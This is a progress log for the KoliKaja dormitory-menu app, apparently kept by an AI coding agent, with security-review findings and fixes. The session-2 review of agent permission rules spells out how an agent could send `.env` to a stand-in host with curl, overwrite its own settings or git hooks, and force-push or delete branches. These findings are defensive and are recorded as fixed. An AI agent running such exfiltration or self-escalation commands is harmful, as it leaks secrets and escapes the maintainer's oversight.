# KoliKaja – progress

Status legend: `[ ]` not started · `[~]` in progress · `[x]` done and verified · `[!]` done but NOT verified (reason given)

## Phase 1 – Foundation (completed 2026-11-26)
- [x] Inspect repository – no commits and no code existed; only instructions, skills and docs.
  Findings: no `.gitignore` (so `.env` was not ignored), no `.gitattributes` while `core.autocrlf=true`,
  `jq` missing so both hooks are inactive, Docker CLI present but daemon not running. Environment recorded
  in `docs/ENVIRONMENT.md`.
- [x] Write `docs/ARCHITECTURE.md` – 18 sections: layers, configuration, auth and sessions, authorization and
  tenant isolation, data model, photo pipeline, notifications, moderation, rate limits, contract, deployment,
  clients, licensing notes, extension points. 29 technical decisions recorded as T-01…T-29 in `docs/DECISIONS.md`.
- [x] Create folder structure – layout from ARCHITECTURE §2 with `.gitkeep` placeholders; added `.gitignore`,
  `.gitattributes` (LF), `.editorconfig`; hook scripts marked executable.
- [x] Define database schema (migrations 0001–0015, up and down) – 21 tables in 15 migrations
  (SPEC §6 tables + `refresh_tokens`, `password_reset_tokens`, `meal_categories`, `user_avatars`,
  `announcements`, `user_sanctions`; see T-12). Composite foreign keys as tenant backstop.
  Verified on real PostgreSQL 17.5 (embedded binaries) with golang-migrate v4.20.1, see the verification log.
  PostgreSQL inside Docker Compose: not verified (phase 3).
- [x] Define OpenAPI 3.1 contract (`docs/api/openapi.yaml`) – 84 paths, 112 operations, 136 schemas;
  `x-required-role`, `x-api-key-scopes`, `x-rate-limit` on operations. `redocly lint` passes.
  Client regeneration: not applicable yet (no client projects exist; `scripts/gen-clients.sh` is created in
  phases 4–6). Breaking-change check (`oasdiff`): not applicable (first version, tool not installed).
- [x] Legal audit (scoped to phase 1 files) – `docs/LEGAL_AUDIT.md`.
- [x] Security review of the design (`security-reviewer` subagent) – see "Security review" below.

### Security review (2026-11-26, phase 1 design)
The `security-reviewer` subagent reviewed `docs/ARCHITECTURE.md`, all migrations and the full contract.
Verdict before fixes: "blocking findings present" (no critical or high findings; 7 medium, 5 low, several info).
All findings were addressed in the design before committing; the reviewer was not run a second time.

| Severity | Finding | Resolution |
|----------|---------|------------|
| medium | Refresh did not check refresh-token expiry or session client type | Refresh algorithm rewritten (ARCHITECTURE §4.3): idle expiry enforced, client type must match endpoint, used token is always reuse; contract descriptions updated |
| medium | Empty `TRUSTED_PROXIES` default would merge all clients into one rate-limit key | Compose sets it to the fixed `frontend` subnet; right-most untrusted hop; Caddy overwrites `X-Forwarded-For`; warning when empty (§3.4, §11, §13). Session 3: the MVP stack has no proxy, so the variable is empty and the API logs a warning in production (T-46). |
| medium | `/storage` on the app origin exposed cookies and a script-capable surface | Proxy forwards only `POST /storage/<bucket>`, strips `Cookie`/`Authorization`, adds `CSP: sandbox`, `nosniff`, attachment; policy returns 204; separate origin recommended (§8, T-28) |
| medium | Global admin could make themselves admin of any private dormitory | Only existing unbanned members, never self, no membership creation, required reason sent to dormitory staff; `joined_via = 'admin_assigned'` removed from the schema (§5.5, T-09) |
| medium | Admin reset tokens allowed silent takeover | No tokens for self or other global admins; owner notified (`account.password_reset_issued`); 32-byte tokens; consumed on password change and deletion (§4.8, T-08) |
| medium | API keys and invitations outlived their creator's admin rights | Revoked automatically in the same transaction when the creator loses the role (§4.7, T-16) |
| medium | Reported moderators/admins could see and dismiss reports about themselves | New `reports.subject_user_id`; routing by the subject's role; reports about admins auto-escalated (§10, T-29) |
| low | Sanction `user_id` not tied to the dormitory; report could concern another user | Must be current or former member (`404`); composite FK `(report_id, user_id)` → `reports (id, subject_user_id)` |
| low | Logout needed an unexpired access token | Logout accepts a validly signed expired access token; always clears cookies (§4.2) |
| low | Trusted average with one trusted rater revealed an individual rating; self-flagging | Trusted average only when ≥ 3 trusted ratings; nobody sets their own flag |
| low | `audit_logs` allowed TRUNCATE and any DELETE | Triggers reject TRUNCATE and DELETE of rows younger than 30 days; retention ≥ 30 days (T-21). DB role split stays a phase 3 option |
| low | Registration and e-mail change reveal registered addresses | Accepted risk, documented (T-27) |
| info | Draft-menu children, Origin `null`, API key parsing, single GET on complete, evidence of deleted reported photos, targeted login lockout, session data on account deletion, `menus:read` aggregates | All documented in ARCHITECTURE §4.4, §4.7, §4.8, §5.3, §8, §11 and the contract conventions |

Phase 2 must implement and test these rules; the authorization test tables in `apps/api/tests/authz/`
must cover the report routing, the sanction target rules and the global-admin assignment limits.

## Session 2 – repository split, CI, authorization matrix, security gates, UI direction (2026-11-26 – 2026-11-28)
No backend, web or mobile features were implemented (as instructed).
- [x] **Repository split (D-06).** `apps/android` and `apps/ios` with their CLAUDE.md files and skills moved to
  madarlevi/kolikaja-android and madarlevi/kolikaja-ios; `CLAUDE.md`, `ARCHITECTURE.md`, skills and agents of
  this repository updated. Decisions D-06…D-12 and T-30…T-44 recorded.
- [x] **LICENSE**: official text downloaded with `curl -fsSL https://www.gnu.org/licenses/agpl-3.0.txt`, never
  edited: 34 523 bytes, SHA-256 `0d96a4ff68ad6d4b6f1f30f713b18d5184912ba8dd389f86aa7710db079abcb0`; the same
  bytes are in all three repositories.
- [x] **Authorization matrix** `docs/api/authz-matrix.md`: 112 rows for 112 operations, generated from the
  contract; `scripts/check-authz-matrix.sh` passes locally and in CI. 70 dormitory-scoped or
  membership-derived operations, every one with a planned `TestAuthz_<OperationId>` test (0 implemented).
- [x] **Security tooling** configured and described in `docs/SECURITY-PLAN.md`: gitleaks, golangci-lint with
  gosec, gosec, govulncheck, Semgrep with custom SQL rules (rule tests in CI), CodeQL + `code-scanning-gate`,
  dependency review, npm audit + eslint-plugin-security (active in phase 4), OWASP ZAP baseline (active in
  phase 3), payload harness `apps/api/tests/security` (13 SQL injection + 9 XSS payloads, endpoint list from
  the contract; request tests skipped until the API runs).
- [x] **CI** `.github/workflows/ci.yml`, **release** `.github/workflows/release.yml`, Dependabot, issue
  templates, pull request template; actionlint clean; first CI run on PR #1 – see the verification log.
- [x] **Migrations verified through a container (resolves the phase 1 "not verified" entry, D-08)**: CI job
  "Migrations and schema constraints (PostgreSQL 17)" runs golang-migrate up/down/up and the integration
  tests on a `postgres:17-alpine` service container (run URL in the verification log).
- [x] **UI direction** `docs/DESIGN.md` (documentation only); component library T-30 **to confirm**.
- [x] **Security gate**: `security-reviewer` re-run (below); both high findings fixed, medium and low fixed or
  recorded (T-43, T-44); all CI security jobs green on PR #1 before merge.
- [x] Contract `info.version` 0.1.0; release `v0.1.0` with `openapi-v0.1.0.yaml` – see the verification log.

### Security review – re-run (2026-11-28)
Run by the `security-reviewer` subagent after the repository split and the authorization matrix existed
(started 2026-11-26, interrupted by a rate limit, resumed and finished 2026-11-28). Full report as delivered:

```
KoliKaja security re-run (session 2): design and configuration review, read-only
There are 2 HIGH findings, 5 medium and 5 low. Both HIGH findings are in the agent permission settings and
must be fixed before this session ends.

[SEVERITY: high] The deny rules do not stop force-push, remote deletion or tag pushes
File: .claude/settings.json:30-31, 44-52 (the same in kolikaja-android/.claude/settings.json:15-16 and
      kolikaja-ios/.claude/settings.json:16-17)
Problem: `git push origin:*` and `git push -u origin:*` are prefix allows. The deny rules only catch commands
that start with the denied flag. All of these are auto-approved: `git push origin main --force`,
`git push origin +main`, `git push origin -d feat` and `git push origin feat --delete`,
`git push origin --mirror` and `--prune`, `git push -u origin x -f`, `git push origin v0.2.0` (starts
release.yml, publishes a release and GHCR images that can never be deleted under D-07). No branch or tag
ruleset is documented anywhere, so nothing on the server side stops these either. This breaks D-07 and D-12.
Fix suggestion: Remove both push allows so pushes ask for approval, or allow only exact
`git push -u origin <current-branch>` forms. The maintainer should enable rulesets on `main` and `v*` tags
(block force-push and deletion, require PR and status checks).

[SEVERITY: high] The curl, find and cat allows let the agent exfiltrate secrets and rewrite its own config
File: .claude/settings.json:32, 34, 36-37 (mobile: cat/grep/find)
Problem: `curl -fsSL https://www.gnu.org/licenses/agpl-3.0.txt:*` accepts any extra arguments, e.g.
`... https://evil.example -d @.env` sends a file out, and `... -o .claude/settings.json` or
`-o .git/hooks/pre-commit` overwrites files (self-escalation or code execution). `Read(./.env)` deny rules do
not cover Bash, so `cat .env` is allowed. `find:*` allows `-delete` and `-exec <any command>` unless Claude
Code flags those itself.
Fix suggestion: Replace the curl rule with a fixed script or delete it. Drop the `find:*` and `cat:*` allows,
or enable sandboxing with filesystem and network deny rules.

[SEVERITY: medium] The gate does not actually enforce "no open high/critical"
File: docs/SECURITY-PLAN.md:8-17, 28; .github/workflows/ci.yml:280-282, 307-318, 38-59
Problem: CodeQL `analyze` uploads alerts but never fails the job; dependency review is red (HTTP 403,
dependency graph disabled); no required status checks exist; the `detect` job turns jobs into "skipped",
which counts as passing – deleting `apps/api/go.mod` in a PR would silently switch off every Go security job.
Fix suggestion: Enable the dependency graph and code-scanning merge protection (or check open alerts in CI
through `gh api`), configure required checks, list open code-scanning alerts in the gate record, never use
`continue-on-error` on security jobs.

[SEVERITY: medium] The authz-matrix check can never fail on missing tests
File: apps/api/internal/authzmatrix/matrix.go:86-94, 275-279
Problem: Every non-public operation gets "planned: TestAuthz_X", so the check is always satisfied; a row
switches to "implemented" as soon as a function with that name exists, even an empty one; nothing fails when
phase 2 ends with tests still planned.
Fix suggestion: Add a mode that fails while any scoped row is still planned; have tests register the cases
they cover and check those.

[SEVERITY: medium] Some operations are classified wrongly, and same-dormitory cross-user tests are missing
File: matrix.go:135-159; .claude/skills/authz-tenant-isolation/SKILL.md:24-30
Problem: `/me/notifications*` is marked "own data" although notifications carry `dormitory_id` and are
filtered by active membership; `adminAssignDormitoryAdmin`, `adminResolveReport` and `adminDeleteDormitory`
change tenant data but the matrix only says "global_admin"; same-dormitory BOLA cases have no ownership column
and no test template (`updateComment`, `deleteComment`, `deletePhoto`, `completePhotoUpload`,
`revokeMySession`, `markNotificationRead`, `completeAvatarUpload`); any new top-level path falls through to
"no / n/a" without an error.
Fix suggestion: Reclassify the notification paths, add an ownership column and an "other user's resource →
404" test case, make unknown path prefixes fail the generator.

[SEVERITY: medium] The global-admin limits can be bypassed by demoting first
File: docs/api/openapi.yaml:3209, 3248, 3289; docs/ARCHITECTURE.md:262-270
Problem: Any global admin can demote another (only the last one is protected); afterwards reset tokens and
sanctions against that user are allowed. The "made visible" control for taking over an ordinary account is a
notification inside the account being taken over, which the attacker can mark read.
Fix suggestion: Block reset tokens and sanctions for anyone who was a global admin in the last N days, notify
all global admins on demotion, show reset events outside the taken-over account.

[SEVERITY: medium] The release workflow does not tie releases to `main` or to a passing CI run
File: .github/workflows/release.yml:29-41, 57-63
Problem: Any `v*` tag on any commit publishes a release; the `images` job has no `needs: contract`, so images
are pushed even when the tag/version check fails. Releases are permanent.
Fix suggestion: Check that the tagged commit is an ancestor of `origin/main`, add `needs: contract`, use a
protected `release` environment with a required reviewer.

[SEVERITY: low] The migration test wipes whatever database it is pointed at
File: apps/api/tests/integration/migrations_test.go:84 – `m.Down()` without a guard.
Fix suggestion: Refuse unless the database is empty or its name matches *_test / *_ci.

[SEVERITY: low] Escalated reports can reach their own subject
File: openapi.yaml:3502, 3534 – a global admin who is also a dormitory admin receives escalated reports about
themselves, including the reporter's identity.
Fix suggestion: Exclude reports whose subject is the caller and document it.

[SEVERITY: low] The Semgrep SQL rule is easy to evade, and test code is not scanned
File: .semgrep/go-sql-string-building.yml:22-41 – misses `q = fmt.Sprintf(...)`, `var q =`, `q = q + x`,
`q := sb.String()`, context-free variable forms, `strings.Join/Replace`; no `.semgrepignore`, so the default
ignore skips tests/ and *_test.go.
Fix suggestion: Taint-mode rule; add a `.semgrepignore`.

[SEVERITY: low] The secret-file hooks fail open
File: .claude/hooks/block-secret-files.sh:8 (all three repositories) – jq is missing so the hook does nothing;
`.env.staging` and similar names are not covered; no Edit(./.env*) deny rules.
Fix suggestion: Fail closed when jq is missing; add Edit/Write deny rules.

[SEVERITY: low] Some build tools are fetched at run time without a pin or hash
File: ci.yml:88, 242; mobile scripts/gen-client.sh:41; mobile ci.yml:85; ios ci.yml:137 – npx transitive
dependencies, the OpenAPI Generator JAR, semgrep from PyPI, the ZAP `stable` image, `go-version: stable`,
`brew install swiftlint`.
Fix suggestion: Pin with lockfiles or hashes where possible.

[SEVERITY: info] payloads.go:51 "unicode-escape" equals "script-tag"; ARCHITECTURE §12 says swift5 while the
iOS script uses swift6; audit_logs.occurred_at can be set by the application, so backdated rows can be
deleted at once.

Scope reviewed: ARCHITECTURE §3.4, §4, §5, §8, §11, §12, §19; migrations 0001-0005 and 0012-0015 in detail;
contract paths outside the dormitory prefix plus report, admin and export operations; all 112 matrix rows,
matrix.go, spec.go, the authzmatrix CLI and check-authz-matrix.sh (ran it: ok); ci.yml, release.yml,
Dependabot, CodeQL config, both mobile CIs, gen-client.sh and the pins (all 16 pinned action SHAs checked
against their upstream tags with git ls-remote: all match; contract SHA-256 matches openapi.yaml); the three
settings.json files and hooks; the security harness, migration test, Semgrep rules, .golangci.yml and the
three suppressions (acceptable); SECURITY-PLAN.md.
Not reviewed: migrations 0006-0011 line by line; every contract schema; DESIGN and DECISIONS beyond D-06–D-12;
constraints_test.go and endpoints.go; mobile CLAUDE.md files and security-reviewer agents; actual GitHub
repository settings and PR #1 run logs; runtime behaviour (no implementation yet).
Verdict: blocking findings present (2 high). This report lists what was checked; it does not say the design
is secure.
```

| Severity | Finding | Resolution |
|----------|---------|------------|
| **high** | Push allows auto-approve force pushes, deletions and tag pushes | **Fixed** (maintainer approved, D-12): `git push origin:*` and `git push -u origin:*` allows removed in all three repositories; every push goes through the normal permission check. Rulesets for `main` and `v*` recommended to the maintainer (SECURITY-PLAN §7). |
| **high** | curl, cat and find allows allow exfiltration and config rewrites | **Fixed** (maintainer approved): curl rule (LICENSE already fetched), `cat:*` and `find:*` removed in all three repositories. Residual: `grep:*` (T-44 (3)). |
| medium | Gate does not enforce "no open high/critical" | **Fixed**: `code-scanning-gate` job; Go, migration and CodeQL Go jobs unconditional; dependency graph enabled by the maintainer (dependency review green); required checks and merge protection recommended (T-44 (1)). |
| medium | Matrix check cannot fail on missing tests | **Fixed**: `AUTHZ_REQUIRE_TESTS=1` / `-require-tests` (fails on 70 planned rows today; switched on when phase 2 closes). Empty test functions: T-44 (5). |
| medium | Misclassified operations, no ownership checks, unknown prefixes pass | **Fixed**: `/me/notifications*` derived from memberships; object-level checks in the "Tenant check" column for 28 operations; unknown path prefixes fail the generator; skill template has the same-dormitory "other member's resource" case. |
| medium | Global-admin limits bypassable by demotion | **Fixed** (design): no reset tokens or sanctions for users who were global admins in the last 30 days; `admin.oversight` notifications to all other global admins on grants, revocations, reset tokens and instance-wide sanctions (migration 0012, contract, ARCHITECTURE §4.8, §5.5). |
| medium | Release not tied to `main` | **Fixed**: ancestor-of-`origin/main` check; `images` needs `contract`. Protected `release` environment recommended (T-44 (1)). |
| low | Migration test wipes any database | **Fixed**: refuses databases not ending in `_test`, `_ci` or `_it`. |
| low | Escalated reports reach their subject | **Fixed** (contract and ARCHITECTURE §5.5, §10). |
| low | Semgrep rule evasions; tests not scanned | **Fixed**: 11 more patterns with test cases; `.semgrepignore` so test code is scanned. Taint mode deferred. |
| low | Hooks fail open | **Recorded** (T-44 (2)): fail-closed would block every edit until `jq` is installed; maintainer installs `jq`. |
| low | Unpinned run-time downloads | **Partly fixed**: mobile `go-version` pinned to 1.27.4; the rest recorded (T-44 (4)). |
| info | Duplicate payload; swift5 note; backdated audit rows | False positive (T-44 (7)); ARCHITECTURE §12 corrected; deferred to phases 2–3 (T-44 (6)). |

Not re-reviewed by the subagent after the fixes; the CI run on the fixed commit is the verification.

## Session 3 – backend MVP, one-command Docker start, README (2026-11-28)
Scope chosen by the maintainer (D-13): core backend + `docker compose up` + Android MVP; iOS later.
This repository's part is on branch `feat/api-mvp-docker`.
- [x] **Backend MVP** (T-45): 23 operations – meta and health, register, native login/refresh/logout, `/me`,
  memberships, dormitory search/create/get/join, menus (list, create, today, week), meal detail and stats,
  ratings and recommendations (put/delete). Bearer tokens only; other operations answer `404`.
  Verified locally against PostgreSQL 17 (embedded): unit tests, 17 `TestAuthz_*` tests plus extra
  former-member/suspension/deleted-dormitory cases, 19 flow tests, integration tests (see verification log).
- [x] **Admin CLI** `cmd/admin`: `promote`, `demo-data` (T-47), `init-secrets` (T-46). Migrations runner `cmd/migrate`.
- [x] **One-command Compose start** (T-46): `docker-compose.yml`, `deploy/docker/api.Dockerfile`, `.dockerignore`,
  `deploy/env.example` (optional, no secrets), `deploy/scripts/smoke-test.sh`. Local container-equivalent smoke
  test of the binaries with the Compose environment variables: PASS. Docker image and Compose stack verified by
  the CI `docker` job on PR #3 (https://github.com/madarlevi/kolikaja/actions/runs/46150503881).
- [x] **README.md** (quick start, first administrator, demo data, Android testing, configuration, operations,
  development, licence, trademarks) and **THIRD_PARTY_LICENSES.md**.
- [x] CI: database job runs `tests/integration`, `tests/authz`, `tests/flows` (`-p 1`); Docker job builds the
  image, starts the stack without `.env`, runs the smoke test, hardening checks, the injection payload harness,
  a log check and a restart check; ZAP targets `/api/v1/meta`; release images get explicit OCI labels.
- [x] `security-reviewer` and `legal-auditor` subagents run on the changes (tables below); findings fixed or recorded.
- [x] Authorization matrix regenerated: 17 tests implemented, 87 planned.
- [x] **Android MVP** (madarlevi/kolikaja-android PR #2, squash-merged as f4277b9; its `docs/PROGRESS.md` and
  decisions A-06…A-14): server address, login/registration, dormitories, today/week menus with one-tap rating, meal
  details, settings, About and licences; `security-reviewer` (1 high, 2 medium fixed) and `legal-auditor` (3 medium
  fixed) run. CI builds and uploads the debug APK (`kolikaja-debug-apk` artifact):
  https://github.com/madarlevi/kolikaja-android/actions/runs/46174171402. Not tested on a device by the agent.
- [ ] iOS app: later (D-13).

### Security review (2026-11-28, session 3 backend MVP)
No critical or high findings. Fixes are in the same pull request; not re-reviewed by the subagent, the CI run is
the verification.

| Sev | Finding | Resolution |
|-----|---------|------------|
| medium | M1 login brute force: no per-account ceiling across IPs; IPv6 keyed by full address | Fixed: ≤ 100 failed logins per account per hour across all clients (then 429), 5/min per client+account, IPv6 rate-limit keys by /64. Exponential back-off: deferred (T-53). |
| medium | M2 limiter memory: raw e-mail in keys, unbounded map | Fixed: e-mail length checked first, keys hold a hash, table capped at 200 000 keys (fail closed with 429). |
| medium | M3 only the first `X-Forwarded-For` line read | Fixed: all header lines joined before the right-to-left walk; unit test with two lines. |
| medium | M4 plain HTTP published on all interfaces | Fixed: published on `127.0.0.1` by default (`HTTP_BIND=0.0.0.0` for LAN phone tests, documented); startup warning for production with a non-loopback `http://` address. |
| medium | M5 small-group statistics reveal individual ratings | Fixed (T-52): aggregates only from 3 contributions (average, distribution, trusted count, recommendation counts); contract descriptions updated. |
| low | L1 refresh ignored instance bans and deleted accounts | Fixed: banned → 403 `account_banned` and session revoked; deleted → 401 and session revoked; tests. |
| low | L2 suspended users could rejoin or create dormitories | Fixed: `RequireWritable` in join and create; tests. |
| low | L3 no warning for empty `TRUSTED_PROXIES` | Fixed: startup warning in production (correct when clients connect directly). |
| low | L4 30-meal cap still validated every meal | Fixed: early 422. |
| low | L5 `/readyz` query per call | Fixed: result cached for one second. |
| low | L6 no per-request timeout | Fixed: 15 s context deadline; deadline errors map to 503 `service_unavailable`. |
| low | L7 bidi and zero-width characters accepted | Fixed: rejected in every validated text field (ZWJ allowed for emoji). |
| low | L8 every service mounted the whole secrets volume; postgres kept all capabilities | Fixed: `db-secrets` and `app-secrets` volumes (PostgreSQL and `migrate` never see the JWT key); postgres `cap_drop: ALL` + the five capabilities its entrypoint needs. |
| low | L9 missing authorization template cases | Fixed: former member, deleted dormitory, instance-wide suspension, forged query/body parameters, other member's recommendation, private dormitory search. |
| low | L10 refresh branches untested | Fixed: concurrent refresh (one 200, one 401, session revoked), web session on the native endpoint, banned and deleted accounts. |
| info | I1–I7 | Recorded in T-53. |

### Legal audit (2026-11-28, session 3) – details in `docs/LEGAL_AUDIT.md`
1 high, 3 medium, 6 low. Fixed: image now carries LICENSE, THIRD_PARTY_LICENSES.md and the licence files of all
linked modules (high); release images get `org.opencontainers.image.licenses=AGPL-3.0-only`; ARCHITECTURE no
longer claims an unverified CI result; demo meals carry no invented allergen data; README wording on data
visibility, logging, AGPL §13 and §4–6, trademarks and allergen reliability; `SOURCE_CODE_URL` validated;
go.mod header. Deferred: CI licence policy for dependency review (T-53).

## Session 4 – web app on the same port, menu integration API, dormitory administration (2026-11-28)
Maintainer request: the Docker setup ships the web frontend from this repository and serves it with the API on
one port; a second, documented API lets the dormitory's menu application send menus; administrators can edit
menus in the web app as a fallback; admin panel with weekly menu editor, dormitory settings, members and roles,
invitation codes; custom ratings maybe later (T-61). Branch `feat/web-admin-integration`. Decisions T-54…T-63.
- [x] **Contract 0.2.0**: new operation `importMenus` with `MenuImportRequest/Item/Meal/Result`; Redocly valid;
  authorization matrix 113 operations, **44 `TestAuthz_*` implemented** (17 before), 61 planned.
- [x] **Web sessions** (ARCHITECTURE §4.4, T-55): `loginWeb`, `refreshWeb`, cookie logout; HttpOnly access and
  refresh cookies, signed double-submit CSRF token, `Origin` check; refresh tokens bound to their client type.
- [x] **API keys** (§4.7): create/list/revoke for dormitory administrators, `X-API-Key` authentication,
  scopes, expiry, per-key rate limit with `Retry-After`, audit actor `api_key`; keys never reach user-only
  operations (`403`) or other dormitories (`404`).
- [x] **Menu integration** (T-56): idempotent `importMenus`; guide `docs/integration/menu-api.md`.
- [x] **Dormitory administration** (T-57): update/delete/leave, members, invitations (preview/redeem), meal
  categories, menu and meal update/delete; last-administrator protection; credentials revoked with authority.
- [x] **Web app** `apps/web` (T-59): login, registration, onboarding (invitation code, public directory, create
  dormitory), today, week, meal detail with one-tap rating + undo and recommendation, profile (dormitories,
  leave, language, theme, About with licences), admin area (weekly menu editor, categories, members, invitations,
  API keys, settings incl. deletion); Hungarian default and English; loading/empty/error/offline states.
- [x] **Single port** (T-54, image and Compose verified by CI run https://github.com/madarlevi/kolikaja/actions/runs/46253064402): the API process serves the web build (`WEB_DIR`); the image builds it in a Node
  stage; Compose still publishes one port; smoke test extended (web root, SPA fallback, asset caching,
  licences file, JSON 404 under `/api`, cookie login + CSRF refusal, API-key import twice, key on `/me`).
- [x] Web licences file generated at build time (T-60); THIRD_PARTY_LICENSES.md section for the web bundle.
- [x] Docs: README (web app, admin panel, menu integration, configuration), ARCHITECTURE §4.4, §7, §11, §13,
  §14, DECISIONS T-54…T-63, `deploy/env.example` and Compose (`AUTH_COOKIE_SECURE`).
- [ ] Deferred (T-62): PWA, Web Locks refresh coordination, `vitest-axe`, photo/comment/notification/profile-edit
  screens, logo. The main JS chunk is 594 kB (187 kB gzip): performance budget to revisit.

### Security review (2026-11-29, session 4 web sessions, API keys, administration, web app)
Run by the `security-reviewer` subagent on the uncommitted changes. No critical or high findings.

| Sev | Finding | Resolution |
|-----|---------|------------|
| medium | M1 an administrator could demote another administrator (contradicted T-57, §5.2 and the matrix) | Fixed: the equal-or-higher rule applies to administrators too; test now expects 403; ARCHITECTURE §5.2 states it explicitly. |
| medium | M2 operations that accept API keys had no key cases in their `TestAuthz_*` | Fixed: read, write, other-dormitory, stats-only and instance-key rows for list/create/today/week menus, meal and meal statistics, incl. drafts and null per-user fields. |
| medium | M3 gaps in authorization and CSRF tests | Fixed: CSRF token of another session, Origin = Host and other port, Secure cookie names, logout without CSRF or cross-site, admin leaving and dormitory deletion revoke keys and codes, moderator on moderator, expired/exhausted/deleted-dormitory codes, key on invitations, invitation 429, suspended administrator, `409 last_admin` via leave; misnamed case fixed. |
| low | Logout cleared cookies before Origin and CSRF checks | Fixed: same-origin required, cookies cleared only after CSRF passes or for an unusable token. |
| low | Dormitory administration writes skipped the suspension check | Fixed: suspension checked for dormitory update/delete, members, invitations, API keys; tests. |
| low | Concurrent demotion/leave could remove the last administrator | Fixed: dormitory row locked (`FOR NO KEY UPDATE`) before counting administrators; leave re-reads the role under the lock. |
| low | Role checked outside the write transaction for keys and invitations; key auth ignored the creator | Fixed: re-check with `FOR SHARE` in the transaction; keys authenticate only while their creator is an active administrator. |
| low | JWT key rotation invalidated every CSRF token | Fixed: tokens signed with the key from `JWT_SECRET_PREVIOUS` accepted. |
| low | Secure flag and Origin scheme weakened by configuration | Fixed: production + https + `AUTH_COOKIE_SECURE=false` stops startup; Secure mode requires https origins in the Host branch. |
| low | Failed key auth not limited or audited; usage written before the per-key limit | Partly fixed: usage written only for allowed requests. Pre-auth limit and audit of failures recorded in T-63 (1), (2); ARCHITECTURE §4.7 corrected. |
| low | Local PostgreSQL data directory not ignored | Fixed: `apps/api/data/` and `apps/api/*.log` in `.gitignore` and `.dockerignore`. |
| info | `WHERE id = $1` alone in import and invitation read-back; nil-dormitory keys; category folding; secrets in the mutation cache; CSRF cookie preference; `safeNext`; `SOURCE_CODE_URL` | Fixed (dormitory condition added; nil-dormitory keys get 404; `EqualFold` everywhere; `gcTime: 0` and reset on close; `__Host-kk_csrf` preferred; origin check in `safeNext`; the URL was already validated as http(s) in session 3). |
| info | Invitation bucket per user only; DNS rebinding; Radix `<style>` vs CSP; base image digest | Recorded in T-63 (4)–(7). |

Focused re-review of the fixes by the `security-reviewer` subagent (2026-11-29): every finding above confirmed
fixed, lock order checked by hand (no cycle), verdict "no blocking findings". Three new low findings, all fixed:

| Sev | Finding | Resolution |
|-----|---------|------------|
| low | `updateMember`/`removeMember` used the caller's role read before the transaction | Fixed: role re-read under the dormitory lock (`removeMember` now takes the same lock). |
| low | Keys kept working while their creator was suspended, banned or deleted | Fixed: `AuthenticateKey` also requires an undeleted creator without an active ban or suspension; tests. |
| low | `HTTPS://` (upper case) disabled Secure cookies, HSTS and the production guard | Fixed: scheme compared case-insensitively once (`PublicHTTPS`); config test cases. |
| info | Revoke paths without in-transaction role check; no concurrency tests for the locks | Recorded in T-63 (8), (9). |


### Legal audit (2026-11-29, session 4) – details in `docs/LEGAL_AUDIT.md`
Two passes. Fixed: licences file covers dependencies, required peers and injected build-tool code (92 packages,
allowlist), `LICENSE.txt` served and copied into the image's web stage (high), web legal notice (copyright,
no-warranty, licence, source, third-party licences, trademark sentence, operator links) on the About section and
the login/registration pages, `AGPL-3.0-only` wording, headers, THIRD_PARTY_LICENSES.md, T-60, contract wording,
ignore rules for local database files; image items marked "not verified" until CI runs.

## Session 5 – published container images (2026-11-29)
Maintainer request: GitHub builds the container image, and an installation needs only `docker-compose.yml` and
`docker compose up -d`. Branch `feat/ghcr-images`. Decision T-64.
- [x] `.github/workflows/images.yml`: multi-platform image (`linux/amd64`, `linux/arm64`, cross-compiled) pushed
  to `ghcr.io/madarlevi/kolikaja` with `GITHUB_TOKEN`; `:edge` + `:sha-<commit>` on every push to `main`, called by
  `release.yml` for `:X.Y.Z`, `:X.Y`, `:latest`; SBOM and provenance attestations.
- [x] `docker-compose.yml` pulls `ghcr.io/madarlevi/kolikaja:${KOLIKAJA_VERSION:-latest}` (no `build:`);
  `docker-compose.build.yml` builds from the repository; CI builds through `COMPOSE_FILE` and checks that the
  standalone file has no build section.
- [x] README quick start (download one file), updates (`docker compose pull`), `deploy/env.example`
  (`KOLIKAJA_VERSION`), ARCHITECTURE §13, DECISIONS T-64.
- [x] CI on PR #6 green (all 15 checks, build override): https://github.com/madarlevi/kolikaja/actions/runs/46257069630
- [x] First push from `main`: https://github.com/madarlevi/kolikaja/actions/runs/46257421339 published `:edge` and
  `:sha-9c838b8` with `linux/amd64`, `linux/arm64` and attestation manifests; the package is public (anonymous
  pull token and manifest fetch: HTTP 200). OCI annotations still carried GitHub's `AGPL-3.0`; fixed to
  `AGPL-3.0-only` (manifest and index level) in the follow-up.
- [x] `:latest` exists since release v0.3.0 (session 6).

## Session 6 – one-file install and first-run setup (2026-11-29)
Maintainer request: installing should look like Jellyfin – create a folder, create `docker-compose.yml`, paste the
file, `docker compose up -d`, create the administrator in the web UI – and the instance must not be limited to
localhost. Branch `feat/easy-install`. Decisions T-65, T-66; contract 0.3.0.
- [x] Contract 0.3.0: `completeSetup` (`POST /auth/setup`), `InstanceMeta.setup_required`, `403 setup_required` on
  `register`, error codes `setup_required`/`setup_completed`; Redocly valid; matrix 114 operations; client regenerated.
- [x] API: setup only while the instance has no account (advisory lock, re-check, audit row), shared `register` rate
  limit; migrations on start (`MIGRATE_ON_START`); JWT key generated into `DATA_DIR/jwt_secret` (0600); database
  defaults to the Unix socket `/run/postgresql` without a password; `PUBLIC_BASE_URL` optional.
- [x] Web: setup page; every route leads there while setup is open; register shows `setup_required`.
- [x] `docker-compose.yml`: `kolikaja` + `kolikaja-db` (no TCP listener, socket volume), `8080:8080`, no settings;
  `secrets-init` and `migrate` services removed; CI checks no TCP listener, key file mode, token valid after restart.
- [x] Docs: README install section (paste-and-run), configuration under `environment:`, backups and updates;
  ARCHITECTURE §4.8 and §13; DECISIONS T-65, T-66; `deploy/env.example`; menu-api guide.
- [x] Local checks (2026-11-29): gofmt, go vet, go test, golangci-lint 0, gosec 0; database tests (5 packages incl.
  `tests/firstrun`: concurrent setups, shared rate limit); Redocly; matrix 114/114; web lint, typecheck, 33/33
  tests, build; real start of the built API on an empty database without any setting (migrations, key generation,
  setup, LAN login, key reused on restart); re-run after the review fixes: all pass (web 33/33).
- [x] CI on PR #8, all 15 checks: https://github.com/madarlevi/kolikaja/actions/runs/46261549442 – the pasted
  compose file (built image) starts with no settings, `setup_required` true, setup through the smoke test, port on
  all interfaces, database with `network_mode: none` and no TCP listener, key file `65532 600`, token valid and
  data kept after a restart, ZAP baseline. Fixed on the way: the restart check ran after the payload harness (which
  calls logout and other writes with the smoke token) and now runs before it; a private IP example in a message
  tripped ZAP rule 2 and now reads `192.168.x.y`.
- [x] Release **v0.3.0** (maintainer approved, 2026-11-29): https://github.com/madarlevi/kolikaja/actions/runs/46261978784
